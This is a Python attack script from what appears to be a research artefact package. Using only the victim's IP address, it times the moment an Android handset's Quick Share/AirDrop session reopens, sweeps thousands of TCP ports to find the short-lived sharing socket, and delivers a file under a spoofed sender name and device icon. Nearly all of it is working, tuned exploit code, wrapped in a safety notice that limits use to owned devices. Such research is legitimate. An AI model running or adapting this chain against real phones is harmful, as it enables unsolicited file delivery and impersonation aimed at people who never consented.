#!/usr/bin/env python3
"""
chain.py. The complete inbound peer substitution attack in one process whose
only input is the target's IP address.

Part of the artefact package for the peer substitution experiments against
com.google.android.mosey (Quick Share AirDrop interoperability). This is the
script behind the paper's central claim, and it exists so that the claim is
demonstrated as a single attack rather than composed from separate experiments:
one of the earlier runs delivered a file but read the port off the handset with
root over USB, and another found the port without root but sent no file.

Four steps, using nothing but an ordinary network socket:

    1. WATCH   the target leave the network and come back. Mosey's sharing
               session takes the handset off Wi-Fi and it rejoins when the
               session ends, which is visible to anyone on the network and is
               the moment the listener becomes reachable. It is the starting
               gun.
    2. SCAN    the ephemeral range with ordinary non-blocking connect() calls,
               in batches, after first learning which ports are permanently
               open and blacklisting them.
    3. PICK    the first unblacklisted port that completes a handshake.
    4. DELIVER a file to it under a name of the operator's choosing, by forking
               inbound_ask.py at that port.

No root, no cable, no Apple hardware in the attack loop, no monitor mode, no
privileged capability of any kind. Success is defined solely as inbound_ask.py
reporting the delivered rung, and the whole event log plus every port dialled
with the rungs it reached is written to JSON.

SAFETY
    This tool transmits, and through inbound_ask.py it puts a consent prompt on
    somebody's screen bearing a device name of the operator's choosing. Run it
    only against a handset you own, or hold written authorisation to test, on a
    network you control. It also sweeps roughly fourteen thousand TCP ports on
    that one address, repeatedly: do not aim it at a host or a network that has
    not consented to being scanned.

    Nothing is sent to any port other than the one the target opened. A port
    that answers but is not the sharing socket receives one connection attempt
    and nothing else.

REQUIREMENTS
    Python 3.8 or later, standard library only (selectors, socket, subprocess,
    resource). External binaries: ping, and ping6 on macOS for an IPv6 target.
    inbound_ask.py must sit beside this file or be given with --deliver. No
    root, and nothing installed on the target.

    Hardware: an Android handset reachable by IP on the same network, plus any
    nearby Apple device to open an AirDrop share sheet and act as the doorbell.
    No ADB, no cable, no monitor mode.

USAGE
    python3 chain.py --host <address> --file <payload> [options]

    python3 chain.py --host 192.168.0.180 --file payload.jpg \\
        --name "NOT-A-REAL-DEVICE-1" --model "MacBookPro18,3" --iface en0 \\
        --lo 32700 --hi 47000 --batch 7200 --timeout 1.2 --seconds 420 \\
        --deliver ./inbound_ask.py --out chain.json

    Only --host and --file are required. go_chain.sh is the operator-facing
    wrapper around this script and supplies the rest.

OUTPUT
    A timestamped commentary on standard output and a JSON record at --out
    holding every event, every port dialled and the rungs each reached. Exit
    status is 0 only on delivery, 1 on failure, and 130 on Ctrl-C, which must
    never be read as success.
"""

import argparse
import json
import os
import platform
import selectors
import socket
import subprocess
import sys
import time

T0 = time.time()
IS_MAC = platform.system() == "Darwin"
EVENTS = []


def now():
    """Return the seconds elapsed since the process started.

    Returns:
        A float rounded to one decimal place, used as the timestamp on every
        line of output and every entry in the JSON record.
    """
    return round(time.time() - T0, 1)


def say(m):
    """Print one timestamped line and append it to the run's event log.

    Args:
        m: the message. It is printed with the elapsed clock in front and
            recorded with both the elapsed time and the wall-clock epoch, so
            the JSON record can be aligned against a packet capture or a
            handset log afterwards.

    Returns:
        None.
    """
    line = f"[t+{now():>6.1f}s] {m}"
    print(line, flush=True)
    EVENTS.append({"t": now(), "epoch": time.time(), "msg": m})


def is_v6(host):
    """Report whether an address is IPv6.

    Args:
        host: address as supplied on the command line.

    Returns:
        True when the address contains a colon, which is sufficient here
        because the argument is always a literal address and never a name.
    """
    return ":" in host


def fam_of(host):
    """Return the socket address family for an address.

    Args:
        host: address as supplied on the command line.

    Returns:
        socket.AF_INET6 for an IPv6 address, socket.AF_INET otherwise.
    """
    return socket.AF_INET6 if is_v6(host) else socket.AF_INET


def alive(host):
    """Test whether the target is currently on the network, without privilege.

    ICMP is tried first and a single TCP knock is used as a fallback, because
    many networks discard ICMP while routing TCP normally, and for IPv6 that is
    the common configuration. A refusal counts as alive: only the host itself
    can generate one.

    The ping flags differ by platform and by family, and getting them wrong
    produces "no ping reply" for an address that was never actually dialled: on
    macOS -W is milliseconds and IPv6 needs the separate ping6 binary, while on
    Linux -W is seconds and ping -6 covers both.

    Args:
        host: address to test.

    Returns:
        True if the host answered either probe, False otherwise.
    """
    if is_v6(host):
        cmd = (["ping6", "-c", "1", "-W", "1500", "-i", "1", host] if IS_MAC
               else ["ping", "-6", "-c", "1", "-W", "2", host])
    else:
        cmd = (["ping", "-c", "1", "-W", "900", "-t", "2", host] if IS_MAC
               else ["ping", "-c", "1", "-W", "1", host])
    try:
        if subprocess.run(cmd, stdout=subprocess.DEVNULL,
                          stderr=subprocess.DEVNULL, timeout=4).returncode == 0:
            return True
    except Exception:                                    # noqa: BLE001
        pass
    # Many networks drop ICMP but still route TCP, and for IPv6 that is the
    # common case. Fall back to a single TCP knock on a port nothing uses.
    try:
        s = socket.socket(fam_of(host), socket.SOCK_STREAM)
        s.settimeout(2.0)
        try:
            s.connect((host, 9))
            s.close()
            return True
        except ConnectionRefusedError:
            return True          # refused means the host is there and routing
        except Exception:                                # noqa: BLE001
            return False
        finally:
            try: s.close()
            except Exception: pass                       # noqa: BLE001
    except Exception:                                    # noqa: BLE001
        return False


def raise_fd(want):
    """Raise this process's open file limit towards `want`, if permitted.

    The sweep opens one socket per port in a batch, so the batch size is capped
    by this limit. The caller reduces --batch to fit whatever is granted.

    Args:
        want: the soft limit desired, in file descriptors.

    Returns:
        The soft limit actually in force afterwards, or 256 if the limit could
        not be read at all.
    """
    try:
        import resource
        soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
        tgt = want if hard == resource.RLIM_INFINITY else min(want, hard)
        if soft < tgt:
            try:
                resource.setrlimit(resource.RLIMIT_NOFILE, (tgt, hard))
            except ValueError:
                pass
        return resource.getrlimit(resource.RLIMIT_NOFILE)[0]
    except Exception:                                    # noqa: BLE001
        return 256


def knock_batch(host, ports, timeout):
    """Attempt a non-blocking connection to many ports at once.

    All the sockets in the batch are started together and then waited on with a
    selector, so the batch costs roughly one timeout rather than one timeout per
    port. A socket whose SO_ERROR is zero has completed its handshake.

    Args:
        host: address to dial.
        ports: iterable of TCP ports.
        timeout: seconds to wait for the whole batch.

    Returns:
        The list of ports that completed a handshake within the timeout.
    """
    # The address family must follow the host. It was hardcoded to AF_INET
    # here at one point, which meant an IPv6 target could not be scanned at
    # all: every connect failed instantly and the sweep reported "nothing
    # open" in three seconds, so the far test appeared to have run when it
    # never had.
    fam = fam_of(host)
    sel = selectors.DefaultSelector()
    socks = {}
    for p in ports:
        try:
            s = socket.socket(fam, socket.SOCK_STREAM)
            s.setblocking(False)
            try:
                s.connect((host, p, 0, 0) if fam == socket.AF_INET6 else (host, p))
            except BlockingIOError:
                pass
            except Exception:                            # noqa: BLE001
                s.close()
                continue
            sel.register(s, selectors.EVENT_WRITE)
            socks[s] = p
        except OSError:
            break
    found = []
    dl = time.time() + timeout
    while socks and time.time() < dl:
        for k, _ in sel.select(timeout=min(0.4, max(0.05, dl - time.time()))):
            s = k.fileobj
            if s.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR) == 0:
                try:
                    ok = s.getsockname()[:2] != s.getpeername()[:2]
                except Exception:                        # noqa: BLE001
                    ok = True
                if ok:
                    found.append(socks[s])

            sel.unregister(s)
            s.close()
            del socks[s]
    for s in list(socks):
        try:
            sel.unregister(s)
            s.close()
        except Exception:                                # noqa: BLE001
            pass
    sel.close()
    return found


def sweep(host, lo, hi, batch, timeout, on_hit=None, still_there=None):
    """Sweep a port range in batches, acting on each hit the instant it lands.

    The callback is what makes this usable against a socket with a short life.
    An earlier design collected every hit across the whole sweep and only then
    delivered, which cost up to eight seconds, and the sharing socket has been
    observed closing in that interval: a scan completed a handshake on a port
    and the delivery attempt seconds later was refused. The contacted socket
    lives about twelve seconds in the shortest observations, so eight seconds of
    delay loses most of them.

    Args:
        host: address to sweep.
        lo: first port, inclusive.
        hi: last port, inclusive.
        batch: ports attempted simultaneously per batch.
        timeout: seconds allowed per batch.
        on_hit: called with each newly answering port as soon as it answers.
            Returning True stops the sweep immediately.
        still_there: called between batches. Returning False abandons the sweep.

    Returns:
        The sorted, de-duplicated list of ports that answered before the sweep
        ended.
    """
    found = []
    p = lo
    while p <= hi:
        # Abandon the sweep if the handset has gone off the network mid-way.
        # Connections to an absent host are not refused, they hang, so a sweep
        # that costs 8 seconds against a live host costs forty against a dead
        # one. Sweeps that ran through the thirty-three seconds when the
        # handset held no address took 56, 40 and 41 seconds and consumed the
        # whole window.
        if still_there is not None and not still_there():
            return sorted(set(found))
        hits = knock_batch(host, range(p, min(p + batch, hi + 1)), timeout)
        for h in hits:
            found.append(h)
            if on_hit is not None and on_hit(h):
                return sorted(set(found))
        p += batch
    return sorted(set(found))


def main():
    """Run the whole chain: baseline, wait for the starting gun, sweep, deliver.

    Returns:
        A process exit status: 0 if a file was delivered, 1 otherwise. Ctrl-C is
        handled by the caller below and exits 130.
    """
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True,
                    help="the victim's ordinary Wi-Fi address, IPv4 or IPv6. "
                         "Required and the only thing this process knows about "
                         "the target. go_chain.sh reads it off the cable once, "
                         "or off the handset's own settings screen.")
    ap.add_argument("--file", required=True,
                    help="payload to deliver. Required. Its name and size "
                         "appear on the consent prompt; go_chain.sh generates "
                         "a small JPEG when none is present.")
    # The name must not match a device the operator actually owns. The default
    # was once the operator's own laptop's real name, which made any entry
    # appearing on any screen ambiguous as to whether it was the attack or the
    # real machine. A fake device must be unmistakably fake.
    ap.add_argument("--name", default="NOT-A-REAL-DEVICE-1",
                    help="the sender name the consent prompt will display. "
                         "Default NOT-A-REAL-DEVICE-1, the name in every "
                         "photograph in the paper, chosen because it cannot be "
                         "confused with a real device. Change it only to show "
                         "that the field is unvalidated, never to impersonate "
                         "a real person or machine.")
    ap.add_argument("--model", default="MacBookPro18,3",
                    help="the sender model, which selects the icon on the "
                         "prompt by substring: iPhone, iPad or Mac. Default "
                         "MacBookPro18,3, which gives the laptop icon in the "
                         "paper's photographs.")
    ap.add_argument("--iface", default="en0",
                    help="our own interface. NOT awdl0: this attack is over "
                         "ordinary Wi-Fi and awdl0 was the tool's old default. "
                         "Used only to scope an IPv6 link-local address. "
                         "Default en0, the usual macOS Wi-Fi interface; set it "
                         "to this host's Wi-Fi interface on any other system.")
    # Every sharing socket observed on this build sits between 32,847 and
    # 46,777: 32847, 32983, 33101, 33723, 34743, 35085, 35417, 36681, 36943,
    # 37539, 38439, 39775, 39919, 42381, 42511, 44979, 45663, 45883, 45999,
    # 46199, 46211, 46777. Scanning below or far above that is wasted time,
    # and time is the whole problem.
    ap.add_argument("--lo", type=int, default=32700,
                    help="first port swept. Default 32700, just below the "
                         "lowest sharing socket ever observed on this build. "
                         "Widen it to the kernel's whole configured range, "
                         "typically 32768 to 60999, to trade sweep time for "
                         "certainty that no session can fall outside it.")
    ap.add_argument("--hi", type=int, default=47000,
                    help="last port swept. Default 47000, just above the "
                         "highest sharing socket ever observed. A session "
                         "above it would be missed, so raise both this and "
                         "--batch when measuring rather than attacking.")
    ap.add_argument("--batch", type=int, default=7200,
                    help="ports dialled simultaneously per batch. Default "
                         "7200, which sweeps the default range in two batches. "
                         "It is capped at runtime by this process's file "
                         "descriptor limit. Lower it for a target behind a home "
                         "router, whose connection tracking table a full-speed "
                         "sweep can exhaust.")
    # Against a live host a closed port refuses immediately, so a short wait
    # costs nothing. Against a dead one nothing refuses, which is why the sweep
    # refuses to run at all while the handset is away.
    ap.add_argument("--timeout", type=float, default=1.2,
                    help="seconds allowed per batch. Default 1.2. A closed "
                         "port on a live host refuses immediately, so this only "
                         "needs to cover the round trip; raise it on a slow or "
                         "lossy path, at the cost of a longer sweep.")
    ap.add_argument("--seconds", type=int, default=420,
                    help="total budget for the hunt, after the baseline. "
                         "Default 420, which covers several attempts at the "
                         "doorbell. Raise it when the person with the Apple "
                         "device is slow to trigger, lower it for a quick "
                         "negative control.")
    ap.add_argument("--deliver", default="",
                    help="path to inbound_ask.py. Empty by default, meaning "
                         "the copy beside this file. Set it only when the two "
                         "are not in the same directory.")
    ap.add_argument("--out", default="chain.json",
                    help="where the JSON record is written. Default "
                         "chain.json in the working directory. go_chain.sh "
                         "points it into a timestamped run folder and then "
                         "reads 'delivered' back out of it.")
    a = ap.parse_args()

    if not os.path.exists(a.file):
        sys.exit(f"no such file: {a.file}")
    tool = a.deliver or os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                     "inbound_ask.py")
    if not os.path.exists(tool):
        sys.exit(f"cannot find the delivery tool at {tool}. Pass --deliver.")

    lim = raise_fd(a.batch + 128)
    if lim < a.batch + 128:
        a.batch = max(256, int(lim) - 128)
    nb = -(-(a.hi - a.lo + 1) // a.batch)

    say("=" * 70)
    say("THE WHOLE CHAIN, NO CABLE, NO ROOT")
    say("=" * 70)
    say(f"victim {a.host}   file {os.path.basename(a.file)}   "
        f"{os.path.getsize(a.file)} bytes")
    say(f"we will appear as: {a.name!r}")
    say(f"scan {a.lo}-{a.hi}, {a.batch} at a time = {nb} batches x {a.timeout}s "
        f"= about {nb*a.timeout:.0f}s per sweep")
    say("")
    say("The ONLY thing this process knows about the victim is its IP address.")
    say("")

    delivered = False
    attempts = []

    # ---------------------------------------------------------------------
    # BASELINE. The handset has other services listening in this range. A
    # scanner that does not know which found two of them before any transfer
    # had happened, dialled both, and spent seventy seconds discovering they
    # were not the sharing socket, by which time the real window had opened
    # and closed. So: learn what is normally open FIRST, and never dial those.
    # ---------------------------------------------------------------------
    say("Learning which ports are normally open, before any transfer.")
    say("Anything found now is background noise and will be ignored later.")
    # Only blacklist a port seen in EVERY baseline sweep. A port seen once
    # might be a transfer socket that happened to be open while we looked, and
    # blacklisting the very thing we are hunting would be the worst outcome.
    seen = []
    for _ in range(3):
        seen.append(set(sweep(a.host, a.lo, a.hi, a.batch, a.timeout)))
        time.sleep(1)
    background = set.intersection(*seen) if seen else set()
    once = set.union(*seen) - background if seen else set()
    say(f"always open, so ignored: {sorted(background) if background else 'none'}")
    if once:
        say(f"seen only sometimes, so still worth dialling: {sorted(once)}")
    say("")
    say("NOW OPEN AIRDROP ON THE iPhone until the Pixel appears, then leave the")
    say("page. Then watch the PIXEL and touch nothing.")
    say("")

    was = alive(a.host)
    ever_up = was
    armed = False               # has the starting gun fired at least once?
    tried = set()               # ports already dialled, do not repeat

    deadline = time.time() + a.seconds
    sprint_until = 0.0

    while time.time() < deadline and not delivered:
        up = alive(a.host)
        ever_up = ever_up or up
        if up != was:
            if up:
                say(">>> THE PHONE IS BACK ON THE NETWORK. The door is open now.")
                sprint_until = time.time() + 50
                armed = True
            else:
                say("    the phone has left the network, so a transfer has begun")
            was = up
        if not ever_up and (time.time() - T0) > 25:
            # Ping is blocked on this network, so there is no starting gun.
            # Hunt continuously instead. Without extending the window here the
            # loop arms itself and then never actually sweeps.
            up, armed = True, True
            sprint_until = time.time() + 10

        # Only hunt inside a window. Outside one there is nothing to find and
        # every wrong guess costs seconds that will be needed later.
        if not (armed and up and time.time() < sprint_until):
            time.sleep(0.4)
            continue

        def deliver(port):
            """Dial one newly answering port and try to deliver the payload.

            Called by sweep() the instant a port answers, mid-sweep, so every
            second spent here is a second the real socket might close in. A
            wrong guess must therefore cost about three seconds rather than
            forty, which is why a wrong port fails at the connect.

            Args:
                port: the port that just answered.

            Returns:
                True once a file has been delivered, which stops the sweep.
                False for a port that is blacklisted, already tried, or turned
                out not to be the sharing socket.
            """
            nonlocal delivered
            if port in background:
                return False                    # always open, so never the socket
            if port in tried:
                return False
            tried.add(port)
            say(f"  >>> NEW PORT {port}. Not there before the transfer. Dialling now.")
            cmd = [sys.executable, tool,
                   "--host", a.host, "--port", str(port),
                   "--name", a.name, "--model", a.model,
                   "--file", a.file, "--iface", a.iface,
                   "--discover-first", "--tid", "none",
                   # The delivery tool's --timeout governs the connect AND the
                   # read that waits for the human to tap Accept, so a short
                   # value gives the operator only that long to reach the
                   # handset: at 4 seconds the prompt was up and the tool hung
                   # up on it, losing two runs of three. 90 seconds is a fair
                   # deadline for a person, and a wrong port still costs only
                   # the connect, which fails immediately.
                   "--timeout", "90", "--wait", "180",
                   "--connect-retries", "1"]
            t1 = time.time()
            try:
                r = subprocess.run(cmd, capture_output=True, text=True, timeout=200)
                out = (r.stdout or "") + (r.stderr or "")
                rc = r.returncode
            except subprocess.TimeoutExpired:
                out, rc = "(the delivery tool ran over its own time limit)", -1
            rungs = {
                "connected": "connected:" in out,
                "discover": "/Discover -> 200" in out,
                "prompt": "RUNG REACHED: the Pixel is showing an accept prompt" in out,
                "delivered": "RUNG REACHED: transfer accepted and delivered" in out,
            }
            attempts.append({"t": now(), "port": port, "seconds": round(time.time()-t1, 1),
                             "exit": rc, "rungs": rungs})
            got = [k for k, v in rungs.items() if v]
            if got:
                print(out, flush=True)
                say("      reached: " + ", ".join(got))
                if rungs["prompt"]:
                    say("      >>> LOOK AT THE PIXEL RIGHT NOW AND PHOTOGRAPH IT. <<<")
            elif "Connection refused" in out:
                say(f"      closed before we knocked ({time.time()-t1:.1f}s). Carrying on.")
            else:
                say(f"      not the sharing socket ({time.time()-t1:.1f}s). Carrying on.")
            if rungs["delivered"]:
                delivered = True
            return delivered

        # A cheap liveness check the sweep can call between batches. Cached for
        # a second so it costs one ping, not one per batch.
        cache = {"t": 0.0, "v": True}

        def still_there():
            """Report whether the target is still on the network, cheaply.

            Called by sweep() between batches. The answer is cached for one
            second so that a sweep costs one ping rather than one per batch. A
            target that never answered at all is treated as present, because on
            a network that discards ICMP its silence carries no information.

            Returns:
                True to continue sweeping, False to abandon the sweep.
            """
            if time.time() - cache["t"] > 1.0:
                cache["v"] = alive(a.host) or not ever_up
                cache["t"] = time.time()
            if not cache["v"]:
                say("      the phone left mid-sweep, so stopping rather than "
                    "grinding through the outage")
            return cache["v"]

        t0 = time.time()
        found = sweep(a.host, a.lo, a.hi, a.batch, a.timeout,
                      on_hit=deliver, still_there=still_there)
        dur = time.time() - t0
        if dur > 20:
            say(f"      that sweep took {dur:.0f}s, which is far too slow. The "
                f"phone was probably off the network for part of it.")
        if not found:
            continue

    # ---------------------------------------------------------------- verdict
    res = {"host": a.host, "name": a.name, "file": os.path.basename(a.file),
           "delivered": delivered, "attempts": attempts, "events": EVENTS}
    with open(a.out, "w") as f:
        json.dump(res, f, indent=1)

    say("")
    say("=" * 70)
    if delivered:
        say("THE FULL CHAIN COMPLETED.")
        say("")
        say("One process, knowing only an IP address, watched the victim rejoin")
        say("the network, found the listening port by scanning, and delivered a")
        say("file under a name it chose. No root, no cable, no Apple hardware.")
        say("")
        say("PHOTOGRAPH THE PHONE. This is the paper's central claim, executed")
        say("as one attack rather than argued from two experiments.")
    elif attempts:
        best = {}
        for at in attempts:
            for k, v in at["rungs"].items():
                best[k] = best.get(k, False) or v
        say("The chain did not complete. How far it got, across all attempts:")
        for k in ("connected", "discover", "prompt", "delivered"):
            say(f"   {k:12s} {'REACHED' if best.get(k) else '  ---  '}")
        say("")
        say("If it reached 'prompt' but not 'delivered', nobody tapped Accept.")
        say("If it reached 'connected' but not 'discover', the port was not the")
        say("sharing socket. Try again; the window is short.")
    else:
        say("No port was ever found, so the chain never started.")
        say("Check that a transfer actually happened while this was running.")
    say(f"written to {a.out}")
    say("=" * 70)
    return 0 if delivered else 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        # This MUST exit non-zero. An earlier revision fell through and exited
        # 0, so pressing Ctrl-C made the wrapper announce a completed chain. A
        # script that claims success when interrupted is worse than useless in
        # a project that reports measured results.
        print("\nstopped by hand. NOTHING WAS DELIVERED.")
        sys.exit(130)
